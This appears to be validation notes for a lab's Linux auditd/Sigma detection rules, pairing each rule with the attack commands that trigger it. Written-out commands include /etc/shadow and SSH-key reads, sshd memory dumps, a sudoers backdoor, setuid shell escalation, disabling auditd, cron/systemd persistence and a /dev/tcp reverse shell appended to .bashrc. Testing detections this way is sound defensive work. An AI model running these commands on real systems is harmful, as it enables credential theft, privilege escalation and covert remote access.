# Validation notes

Every rule ships with the attack command that fires it. Run from the Kali box against the target (or directly on the target as the `lab` user where noted), then confirm with `ausearch -k <key> -i` for auditd rules, or check process telemetry for process_creation rules.

Captured audit excerpts from the lab for each rule live in `tests/sample-events/` — one file per rule, with the trigger command in the header comment. CI replays each file against the rule its header names (`python tests/replay_samples.py`), so the `rule: <file>.yml` part of the header is required. Add an `# expect: no-match` line to a captured event that a filter is supposed to drop (the real nightly rsync, for example) and CI will fail if the rule ever fires on it.

`tests/synthetic-events/` holds hand-edited variants of those captures that pin filter logic until real ones exist. Each header states what was changed. Replace a synthetic case with a captured one when the lab produces it.

## Credential access

### lnx_auditd_etc_shadow_read — T1003.008
```bash
cat /etc/shadow            # as root on target
sudo grep root /etc/shadow # also fires
```
Expected: `type=PATH ... name="/etc/shadow" ... key="cred_shadow_read"`

Backup filter checks (added with the 2026-12-02 filter change, not yet run in the lab):
```bash
sudo rsync /etc/shadow /tmp/s                              # must fire: auid is the lab user's, not 0
sudo cp /usr/bin/rsync /tmp/rsync && sudo /tmp/rsync /etc/shadow /tmp/s   # must fire: exe is not /usr/bin/rsync
```
The nightly root cron rsync (`exe="/usr/bin/rsync" auid=0 tty=(none)`) is the only read that should stay quiet.

CI already checks the logic of all three cases with synthetic events (`tests/synthetic-events/etc_shadow_read.*.log`). What it cannot check is whether the real backup event carries those field values — capture tonight's rsync event, add `# expect: no-match`, and drop it in `tests/sample-events/` to close that.

### lnx_auditd_ssh_private_key_read — T1552.004
```bash
cat ~/.ssh/id_rsa
tar czf /tmp/k.tar.gz ~/.ssh/   # tar fires it too — it reads the key
```
Expected: `key="cred_ssh_key_read"` on the key path.

### lnx_proc_memory_dump — T1003.007
```bash
sudo gcore -o /tmp/sshd_dump $(pgrep sshd | head -1)
sudo dd if=/proc/$(pgrep sshd | head -1)/mem of=/tmp/mem bs=1M count=10
```
FP note: `apport` fired this on the first Ubuntu crash after I enabled it. Excluded by exe in the local deployment; left the rule broad here because I want the signal in the lab.

## Privilege escalation

Note on the `arch=b32` rules: each syscall rule in `lab.rules` has a 32-bit twin under the same key, so the Sigma rules match either path. The 32-bit path has not been exercised yet — it needs a static 32-bit test binary (or an `int 0x80` stub) built off-box, since the target has no internet route. Expect `arch=40000003` and i386 syscall numbers in those events.

### lnx_auditd_sudoers_modification — T1548.003
```bash
echo 'lab ALL=(ALL) NOPASSWD: ALL' | sudo tee /etc/sudoers.d/lab_backdoor
```
Expected: `key="privesc_sudoers_mod"` with `exe="/usr/bin/tee"`. `visudo` edits fire the same watch but are excluded here by exe and picked up by the rule below.

### lnx_auditd_sudoers_visudo_edit — T1548.003
```bash
sudo visudo -f /etc/sudoers.d/lab_test          # interactive admin edit
sudo EDITOR='tee -a' visudo -f /etc/sudoers.d/lab_test <<< 'lab ALL=(ALL) NOPASSWD: ALL'   # the same path, driven by an attacker
sudo rm /etc/sudoers.d/lab_test
```
Expected: `key="privesc_sudoers_mod"` with `exe="/usr/sbin/visudo"` — low severity, and the critical rule above stays quiet. The second command is the known weakness of the split: it is a backdoor that lands at low severity. Not yet run in the lab — no sample event captured; CI covers the logic with synthetic events only.

### lnx_auditd_setuid_syscall — T1548.001
```bash
# classic privesc: sudo -l shows vim, then:
sudo vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
# the resulting shell calls setuid(0) — key="privesc_setuid_syscall"
```
FP note: `passwd` and `sudo` themselves trip the raw syscall watch constantly. The rule filters the known-good exes; without the filter this rule is unusable, with it I get ~0 FP/day in the lab.

### lnx_setcap_abuse — T1548.001
```bash
sudo setcap cap_setuid+ep /usr/bin/python3.12
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```
First line fires the rule. (Second line also trips the setuid syscall watch — nice example of layered coverage.)

## Defense impairment

### lnx_auditd_audit_tampering — T1685.004
These blind the target while they run. Take a snapshot first, run them in this order (the config write has to come before the rules are dropped, or its watch is gone), and reload the policy afterwards.
```bash
echo '-a never,task' | sudo tee /etc/audit/rules.d/zz-blind.rules   # config write
sudo auditctl -e 0                                                   # auditing off
sudo auditctl -e 1                                                   # back on, so the next step is logged
sudo auditctl -D                                                     # drop every loaded rule

# restore
sudo rm /etc/audit/rules.d/zz-blind.rules && sudo augenrules --load
```
Expected, in order: `type=PATH ... name="/etc/audit/rules.d/zz-blind.rules" ... key="impair_audit_tamper"`, then `type=CONFIG_CHANGE ... op=set audit_enabled=0 old=1`, then one `type=CONFIG_CHANGE ... op=remove_rule` per loaded rule. The restore fires the rule again (delete, rewrite of audit.rules, and the `-D` at the top of `lab.rules`) — that is the documented FP. Not yet run in the lab — no sample event captured.

## Persistence

### lnx_auditd_cron_modification — T1053.003
```bash
echo '* * * * * root /tmp/.x -c' | sudo tee /etc/cron.d/keepalive
crontab -e   # as lab user — fires /var/spool/cron watch
```

### lnx_auditd_systemd_unit_write — T1543.002
```bash
sudo tee /etc/systemd/system/systemd-index.service <<'EOF'
[Service]
ExecStart=/tmp/.x
[Install]
WantedBy=multi-user.target
EOF
```
Name chosen to blend into `systemctl list-units` — the watch doesn't care what it's called.

### lnx_auditd_systemd_timer_write — T1053.006
```bash
sudo tee /etc/systemd/system/systemd-index.timer <<'EOF'
[Timer]
OnCalendar=*:0/5
Unit=systemd-index.service
[Install]
WantedBy=timers.target
EOF
sudo systemctl enable systemd-index.timer   # symlink in timers.target.wants/ fires again

# as the lab user, no sudo — the per-user path:
tee ~/.config/systemd/user/index.timer <<'EOF'
[Timer]
OnCalendar=*:0/5
EOF
```
Expected: `type=PATH ... name=".../systemd-index.timer" ... nametype=CREATE` with `key="persist_systemd_unit"`. The general unit-write rule fires on the same events. Not yet run in the lab — no sample event captured.

### lnx_auditd_kernel_module_load — T1547.006
```bash
sudo modprobe dummy   # in-tree dummy network driver, harmless stand-in for a rootkit .ko
sudo rmmod dummy      # clean up — unload is not watched
```
Expected: `type=SYSCALL ... syscall=313 ... comm="modprobe" exe="/usr/bin/kmod" key="persist_kmod_load"` (313 = finit_module), with a `type=KERN_MODULE name="dummy"` record in the same event. Not yet run in the lab — no sample event captured.

### lnx_auditd_authorized_keys_write — T1098.004
```bash
echo 'ssh-ed25519 AAAA... attacker@kali' >> ~/.ssh/authorized_keys
```

### lnx_auditd_shell_rc_write — T1546.004
```bash
echo 'bash -i >& /dev/tcp/192.168.56.10/4444 0>&1' >> ~/.bashrc   # typed at the lab user's prompt
nano ~/.bashrc                                                      # editor write, same watch
```
Expected: `type=PATH ... name="/home/lab/.bashrc" ... key="persist_shell_rc"`. Sample: `shell_rc_write.log` (the echo case).

### lnx_shell_rc_append — T1546.004
```bash
# from Kali — sshd runs this as `bash -c '<command>'`, so the append is on a command line:
ssh lab@192.168.56.20 "echo 'bash -i >& /dev/tcp/192.168.56.10/4444 0>&1' >> ~/.bashrc"
# or on the target:
bash -c "echo 'bash -i >& /dev/tcp/192.168.56.10/4444 0>&1' >> ~/.bashrc"
```
Expected: a `proc_exec` execve event whose arguments contain `.bashrc` and `>>`. Not yet captured — no sample event.

Note: the same echo typed straight at a prompt does NOT fire this rule — echo is a bash builtin, no process is created — and neither does `nano ~/.bashrc` (editor filter, and the payload is never on a command line). Both are what `lnx_auditd_shell_rc_write` covers. Two data sources, same technique: the process rule sees appends delivered as a command line, the file-watch rule sees every write.
